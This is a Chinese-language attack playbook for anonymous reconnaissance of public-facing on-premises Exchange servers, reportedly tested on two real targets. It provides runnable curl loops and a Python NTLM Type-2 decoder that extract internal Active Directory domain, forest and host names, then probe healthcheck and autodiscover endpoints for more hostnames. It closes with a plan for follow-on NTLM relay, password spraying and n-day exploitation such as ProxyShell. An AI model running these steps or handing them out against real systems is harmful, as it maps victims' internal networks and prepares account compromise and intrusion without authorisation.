# Exchange Server (on-prem) 认证前侦察三连

> 目标画像：Exchange 2016/2019/SE 直接对公网暴露，autodiscover / EWS / ECP 虚拟目录可达。
> 全程 0 凭据，3 个独立请求即可拼出内网 AD 拓扑。
> 本机若有 fake-ip 型代理（Clash 等）必须加 `--noproxy '*'`，否则会拿到代理页造成假 200。
>
> 已在两个独立靶标上实测成立（Exchange 15.2 build，其中一例为 Exchange Server SE）。

---
## Step 0. 前置确认（1 个包）

```bash
T=https://<AUTODISCOVER_HOST>
curl -sk --noproxy '*' -D - -o /dev/null "$T/autodiscover/autodiscover.xml"
# 期望：401 + WWW-Authenticate: Negotiate, NTLM, Basic （顺序不定，含 NTLM 即可）
# 同时记录两个指纹头（有用，别丢）：
#   X-Feserver: <FRONTEND_HOST>    -> 后端前端服务器名（与 Type-2 的 NetBIOSComputer 常互为印证）
#   X-Owa-Version: 15.2.xxxx.x     -> Exchange build，用于 Nday 匹配
#   Basic realm="<内网IP>"          -> 内网地址线索
```

## Step 1. NTLM Type-2 → AD 域 / 林 / 前端主机名

发一个匿名的 NTLM Type-1（固定 base64，不需要用户名），服务端在 401 里回 Type-2：

```bash
NTLM1='TlRMTVNTUAABAAAAB4IIogAAAAAAAAAAAAAAAAAAAAAGAbEdAAAADw=='

for p in /autodiscover/autodiscover.xml /EWS/Exchange.asmx /RPC/rpcproxy.dll /mapi/emsmdb /owa/; do
  echo "== $p"
  curl -sk --noproxy '*' -D - -o /dev/null \
    -H "Authorization: NTLM $NTLM1" "$T$p" \
    | grep -i '^WWW-Authenticate'
done
```

只要出现 `WWW-Authenticate: NTLM TlRMTVNTUAAC...` 就拿后面的 base64 解码（Type-2 的 AV_PAIR 就是内网拓扑）：

```bash
cat > ntlm_type2_decode.py <<'PY'
import base64, sys
b = base64.b64decode(sys.argv[1].strip())
assert b[:8] == b'NTLMSSP\x00', 'not NTLMSSP'
assert int.from_bytes(b[8:12], 'little') == 2, 'not Type-2'
tl = int.from_bytes(b[12:14], 'little'); to = int.from_bytes(b[16:20], 'little')
if tl:
    print('TargetName     =', b[to:to+tl].decode('utf-16le', 'replace'))
il = int.from_bytes(b[40:42], 'little'); io = int.from_bytes(b[44:48], 'little')
names = {1: 'NetBIOSComputer', 2: 'NetBIOSDomain', 3: 'DNSDomain',
         4: 'DNSComputer', 5: 'DNSForest', 6: 'DNSTreeName'}
p = io
while p + 4 <= io + il:
    t = int.from_bytes(b[p:p+2], 'little'); l = int.from_bytes(b[p+2:p+4], 'little'); p += 4
    v = b[p:p+l]; p += l
    if t == 0:
        break
    print(f'{names.get(t, "AV_%d" % t):<14} =', v.decode('utf-16le', 'replace'))
print('flags          = 0x%08x' % int.from_bytes(b[20:24], 'little'))
PY

python3 ntlm_type2_decode.py 'TlRMTVNTUAACAAAA...（Step1 抓到的 base64）'
```

**判据**：能打印出 `NetBIOSDomain` / `DNSDomain` / `DNSForest` / `NetBIOSComputer` 中至少 2 项即成立。
说明：Type-2 是服务端主动下发的 challenge，**不代表任何认证成功**，纯匿名。

## Step 2. healthcheck.htm 匿名回显 FQDN

```bash
for p in /ecp/healthcheck.htm /owa/healthcheck.htm /mapi/healthcheck.htm \
         /rpc/healthcheck.htm /autodiscover/healthcheck.htm \
         /Microsoft-Server-ActiveSync/healthcheck.htm; do
  printf '%-45s ' "$p"
  curl -sk --noproxy '*' -w ' [%{http_code} %{size_download}B]\n' "$T$p"
done
```

**判据**：200 且正文形如 `OK<br/>EXHOST-01.CORP.AD`（大小写不敏感，`<br/>` 可能为大写 `<BR>`）。
不同 healthcheck 路径常分别指向**不同前端服务器**，是拿到≥2 台机器名的关键。
注意：部分部署只在 `/autodiscover/healthcheck.htm` 上开放（/ecp/ 等被拦或 404），所以这条前缀必须一起试。

## Step 3. autodiscover.json 匿名泄露外联 vdir URL

```bash
for proto in ActiveSync Ews Rest Autodiscover; do
  echo "== $proto"
  curl -sk --noproxy '*' \
    "$T/autodiscover/autodiscover.json?Email=probe@<MAIL_DOMAIN>&Protocol=$proto"
  echo
done
```

**期望回显**（典型，Email 用任意地址即可，无需真实用户）：

```json
{"Protocol":"ActiveSync","Url":"https://<MAIL_VHOST>/Microsoft-Server-ActiveSync"}
{"Protocol":"Ews","Url":"https://<MAIL_VHOST>/EWS/Exchange.asmx"}
{"Protocol":"Rest","Url":"https://<MAIL_VHOST>/api"}
```

**判据**：200 + JSON 里 `Url` 非空。`<MAIL_VHOST>` 往往与 Step2 的 FQDN 不是同一台 → 顺带多发现一个对外主机名，并且这就是后续 EWS/ActiveSync 攻击面（口令喷洒、EWS 枚举、ProxyShell 类）的准确入口。

## Step 4. 交叉印证与收尾（避免误报）

三处结果必须能互相自洽才算成立：

| 来源 | 应给出的字段 |
|---|---|
| NTLM Type-2 | NetBIOSDomain / DNSDomain / DNSForest / 主机名 |
| *healthcheck.htm | `HOST.DNSDomain` |
| autodiscover.json | 对外 vdir host（常为另一台） |
| 401 响应头 | X-Feserver 后端名 + X-Owa-Version build |

遇到下面的情况是**假阳性/已加固**，别写结论：

- 200 但 `Content-Length` 与代理默认页一致、`Server` 是代理头 → 没走 `--noproxy '*'`。
- healthcheck 回 `OK` 但没有主机名（无 `<br/>` 后缀）→ 已被剥离或走 LB。
- `autodiscover.json` 404 / 302 到登录页 → 非 2013+ 版本或已被 URL Rewrite 拦。
- 401 里只有 `Negotiate`/`Basic`，无 `NTLM` → 该 vhost 关闭 NTLM，换 EWS / RPC / mapi 端点试。

## 后续利用映射（信息到手之后）

1. **NTLM 中继**：用 Type-2 里的域名/主机名确认目标身份；中继目标优先 SMB/LDAP/HTTP，前提是目标侧未开 SMB 签名/LDAP 签名。
2. **口令喷洒**：拿 NetBIOSDomain + 已知命名规律（如 `名字.姓`）构造账号；先探 AD 锁定策略，速率放慢。
3. **面扩展**：用 autodiscover.json 泄露的对外 vdir host 做 vhost / 证书 SAN / 子域交叉测绘，往往能再挖出 OWA/ECP 独立入口。
4. **版本指纹**：`/owa/` 页面加载的 `/owa/15.2.xxxx/...` 静态路径或 401 的 `X-Owa-Version` 即 Exchange 内部 build，可用于 Nday 匹配。